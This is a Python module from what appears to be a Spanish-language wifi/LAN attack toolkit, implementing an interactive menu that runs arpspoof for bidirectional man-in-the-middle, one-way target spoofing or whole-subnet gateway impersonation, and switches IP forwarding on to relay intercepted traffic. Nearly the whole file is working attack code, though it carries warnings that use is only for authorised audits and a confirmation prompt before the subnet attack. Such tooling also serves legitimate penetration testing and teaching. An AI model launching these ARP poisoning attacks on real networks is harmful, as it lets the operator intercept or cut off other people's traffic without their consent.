#!/usr/bin/env python3
"""Ataques ARP spoofing / MITM sobre la LAN (capa 3).

A diferencia de los ataques wifi del resto del proyecto, el ARP spoofing NO
usa el modo monitor: necesita una interfaz en modo managed, conectada a la red
con una IP, y el reenvio de paquetes (ip_forward) activado para hacer un MITM
real en lugar de un corte de conexion.

Uso EXCLUSIVO en auditorias autorizadas sobre redes propias o con permiso
explicito. Envenenar la cache ARP de terceros es ilegal.

Se apoya en `arpspoof` (suite dsniff). El ataque se lanza en una ventana
externa (igual que deauth/evil twin) y se registra como trabajo en segundo
plano para poder detenerlo despues desde el menu de ataques activos.
"""

from __future__ import annotations

import ipaddress
import subprocess
from typing import Optional

from utilitis.terminal import launchInTerminal
from utilitis.common import (
    RED, GREEN, YELLOW, GRAY, BOLD, RESET,
    requireTools, announce,
)
from utilitis.jobs import registerJob
from config.logEvent import logEvent


def _defaultRoute() -> tuple[Optional[str], Optional[str]]:
    """Obtiene la interfaz y el gateway de la ruta por defecto.

    Returns:
        Tupla (iface, gatewayIp). Cada elemento es None si no se pudo
        determinar (por ejemplo, sin conexion a ninguna red).
    """
    try:
        res = subprocess.run(
            ["ip", "route", "show", "default"],
            capture_output=True, text=True, timeout=5,
        )
    except Exception:
        return None, None

    # Formato tipico: "default via 192.168.1.1 dev wlan0 proto dhcp metric 600"
    tokens = res.stdout.split()
    gatewayIp = None
    iface = None
    if "via" in tokens:
        gatewayIp = tokens[tokens.index("via") + 1]
    if "dev" in tokens:
        iface = tokens[tokens.index("dev") + 1]
    return iface, gatewayIp


def _isValidIp(value: str) -> bool:
    """Indica si una cadena es una direccion IPv4 valida.

    Args:
        value: Cadena a validar.

    Returns:
        True si es una IPv4 valida, False en caso contrario.
    """
    try:
        ipaddress.IPv4Address(value)
        return True
    except ipaddress.AddressValueError:
        return False


def _askIp(prompt: str, default: Optional[str] = None) -> Optional[str]:
    """Pide una IPv4 al usuario, validandola.

    Args:
        prompt: Texto a mostrar.
        default: Valor propuesto si el usuario pulsa ENTER sin escribir nada.

    Returns:
        La IP validada, o None si el usuario no proporciona una valida.
    """
    hint = f" [{default}]" if default else ""
    raw = input(f"{prompt}{hint}: ").strip()
    if raw == "" and default:
        raw = default
    if not _isValidIp(raw):
        announce(f"IP no valida: {raw!r}", level="WARN")
        return None
    return raw


def _ipForwardStatus() -> Optional[str]:
    """Lee el estado actual del reenvio IPv4.

    Returns:
        "1" si esta activado, "0" si no, None si no se pudo leer.
    """
    try:
        res = subprocess.run(
            ["sysctl", "-n", "net.ipv4.ip_forward"],
            capture_output=True, text=True, timeout=5,
        )
        value = res.stdout.strip()
        return value if value in ("0", "1") else None
    except Exception:
        return None


def _setIpForward(enabled: bool) -> bool:
    """Activa o desactiva el reenvio de paquetes IPv4.

    Sin reenvio, el ARP spoofing deja al objetivo sin conexion (DoS) en lugar
    de permitir el MITM, porque los paquetes que llegan a esta maquina se
    descartan en vez de reenviarse al gateway.

    Args:
        enabled: True para activar el reenvio, False para desactivarlo.

    Returns:
        True si el comando se ejecuto correctamente, False en caso contrario.
    """
    value = "1" if enabled else "0"
    try:
        res = subprocess.run(
            ["sysctl", "-w", f"net.ipv4.ip_forward={value}"],
            capture_output=True, text=True, timeout=5,
        )
        return res.returncode == 0
    except Exception:
        return False


def _offerJobControl(proc, title: str, jobType: str, command: str, target: str) -> None:
    """Ofrece dejar el ataque en segundo plano o detenerlo ahora.

    Replica el comportamiento de utilitis.attacks para mantener coherencia: el
    ataque corre en una ventana externa que sobrevive al menu.

    Args:
        proc: Objeto devuelto por launchInTerminal (terminate/wait y pidFile).
        title: Titulo legible del ataque.
        jobType: Tipo corto del ataque, por ejemplo "arpspoof-mitm".
        command: Comando real en ejecucion.
        target: Descripcion del objetivo.
    """
    print(f"\n{GRAY}El ataque corre en una ventana externa.{RESET}")
    print("1. Dejarlo en segundo plano (seguira corriendo)")
    print("2. Detenerlo ahora")
    choice = input("--> ").strip()

    if choice == "2":
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except Exception:
            pass
        print(f"{YELLOW}[*] Ataque detenido. arpspoof reenvia las ARP correctas al cerrarse.{RESET}")
        return

    registerJob(title, jobType, command, proc.pidFile, target)
    print(f"{GREEN}[+] Ataque en segundo plano. Gestionalo desde el menu de ataques activos.{RESET}")


def _launchSpoof(title: str, jobType: str, command: str, target: str) -> None:
    """Lanza un comando de arpspoof en terminal externa y ofrece control.

    Args:
        title: Titulo de la ventana/ataque.
        jobType: Tipo corto del ataque para el registro de jobs.
        command: Comando de arpspoof a ejecutar.
        target: Descripcion legible del objetivo.
    """
    print(f"\n{YELLOW}[*] {title}{RESET}")
    print(f"{GRAY}    {command}{RESET}")
    proc = launchInTerminal(title, command, keepOpen=True)
    if not proc:
        return
    logEvent(f"ARP spoofing: {command}")
    _offerJobControl(proc, title, jobType, command, target)
    input("\nENTER para volver al menu...")


def _mitmBidirectional(iface: str, gatewayIp: str) -> None:
    """MITM bidireccional entre un objetivo y el gateway.

    Usa el flag -r de arpspoof para envenenar ambos sentidos con un solo
    proceso: el objetivo cree que esta maquina es el gateway y el gateway cree
    que esta maquina es el objetivo.

    Args:
        iface: Interfaz managed conectada a la LAN.
        gatewayIp: IP del gateway.
    """
    targetIp = _askIp("IP del objetivo")
    if not targetIp:
        return
    command = f"arpspoof -i {iface} -t {targetIp} -r {gatewayIp}"
    _launchSpoof(
        "ARP spoofing MITM (bidireccional)", "arpspoof-mitm", command,
        f"{targetIp} <-> {gatewayIp} ({iface})",
    )


def _spoofOneWay(iface: str, gatewayIp: str) -> None:
    """Spoofing unidireccional: solo se envenena al objetivo.

    Se le hace creer al objetivo que esta maquina es el gateway. Captura el
    trafico saliente del objetivo hacia la red/Internet.

    Args:
        iface: Interfaz managed conectada a la LAN.
        gatewayIp: IP del gateway que se suplanta.
    """
    targetIp = _askIp("IP del objetivo")
    if not targetIp:
        return
    command = f"arpspoof -i {iface} -t {targetIp} {gatewayIp}"
    _launchSpoof(
        "ARP spoofing (solo objetivo)", "arpspoof-oneway", command,
        f"{targetIp} -> gateway {gatewayIp} ({iface})",
    )


def _spoofSubnet(iface: str, gatewayIp: str) -> None:
    """Envenena a toda la subred suplantando al gateway.

    Al omitir el objetivo, arpspoof anuncia a todos los hosts que esta maquina
    es el gateway. Es muy ruidoso y disruptivo; usar con cautela.

    Args:
        iface: Interfaz managed conectada a la LAN.
        gatewayIp: IP del gateway que se suplanta.
    """
    print(f"{YELLOW}[!] Esto afecta a TODOS los hosts de la red. Muy ruidoso.{RESET}")
    confirm = input("¿Continuar? (s/n): ").strip().lower()
    if confirm not in ("s", "y"):
        return
    command = f"arpspoof -i {iface} {gatewayIp}"
    _launchSpoof(
        "ARP spoofing (toda la subred)", "arpspoof-subnet", command,
        f"toda la subred -> gateway {gatewayIp} ({iface})",
    )


def arpSpoofMenu() -> None:
    """Menu interactivo de ataques ARP spoofing / MITM sobre la LAN."""
    if not requireTools("arpspoof"):
        print(f"{GRAY}    arpspoof forma parte del paquete dsniff (apt install dsniff).{RESET}")
        input("\nENTER para volver al menu...")
        return

    iface, gatewayIp = _defaultRoute()
    if not iface:
        announce(
            "No hay ruta por defecto. Conecta la interfaz a la red (modo managed) antes de usar ARP spoofing.",
            level="WARN",
        )
        input("\nENTER para volver al menu...")
        return

    print(f"\n{BOLD}ARP spoofing / MITM{RESET}")
    print(f"{YELLOW}[!] AVISO: tecnica disruptiva de capa 3. Solo con autorizacion expresa.{RESET}")
    print(f"{GRAY}    Interfaz detectada: {iface}  |  Gateway: {gatewayIp or 'desconocido'}{RESET}")
    fwd = _ipForwardStatus()
    fwdLabel = {"1": f"{GREEN}activado{RESET}", "0": f"{RED}desactivado{RESET}"}.get(fwd, f"{GRAY}desconocido{RESET}")
    print(f"{GRAY}    Reenvio IP (ip_forward): {fwdLabel}{RESET}\n")

    # Permitir corregir el gateway autodetectado (o fijarlo si falto).
    gatewayIp = _askIp("IP del gateway", default=gatewayIp)
    if not gatewayIp:
        input("\nENTER para volver al menu...")
        return

    print("\n1. MITM bidireccional (objetivo <-> gateway) [recomendado]")
    print("2. Spoofing solo al objetivo (unidireccional)")
    print("3. Envenenar toda la subred (suplantar gateway a todos)")
    print(f"{GRAY}--- Reenvio de paquetes ---{RESET}")
    print("4. Activar reenvio IP (necesario para un MITM real)")
    print("5. Desactivar reenvio IP (restaurar al terminar)")
    print("0. Cancelar")

    choice = input("\n--> ").strip()

    if choice == "1":
        _mitmBidirectional(iface, gatewayIp)
    elif choice == "2":
        _spoofOneWay(iface, gatewayIp)
    elif choice == "3":
        _spoofSubnet(iface, gatewayIp)
    elif choice == "4":
        ok = _setIpForward(True)
        announce(
            "Reenvio IP activado." if ok else "No se pudo activar el reenvio IP.",
            level="OK" if ok else "ERROR", say=False,
        )
        input("\nENTER para volver al menu...")
    elif choice == "5":
        ok = _setIpForward(False)
        announce(
            "Reenvio IP desactivado." if ok else "No se pudo desactivar el reenvio IP.",
            level="OK" if ok else "ERROR", say=False,
        )
        input("\nENTER para volver al menu...")
    else:
        return
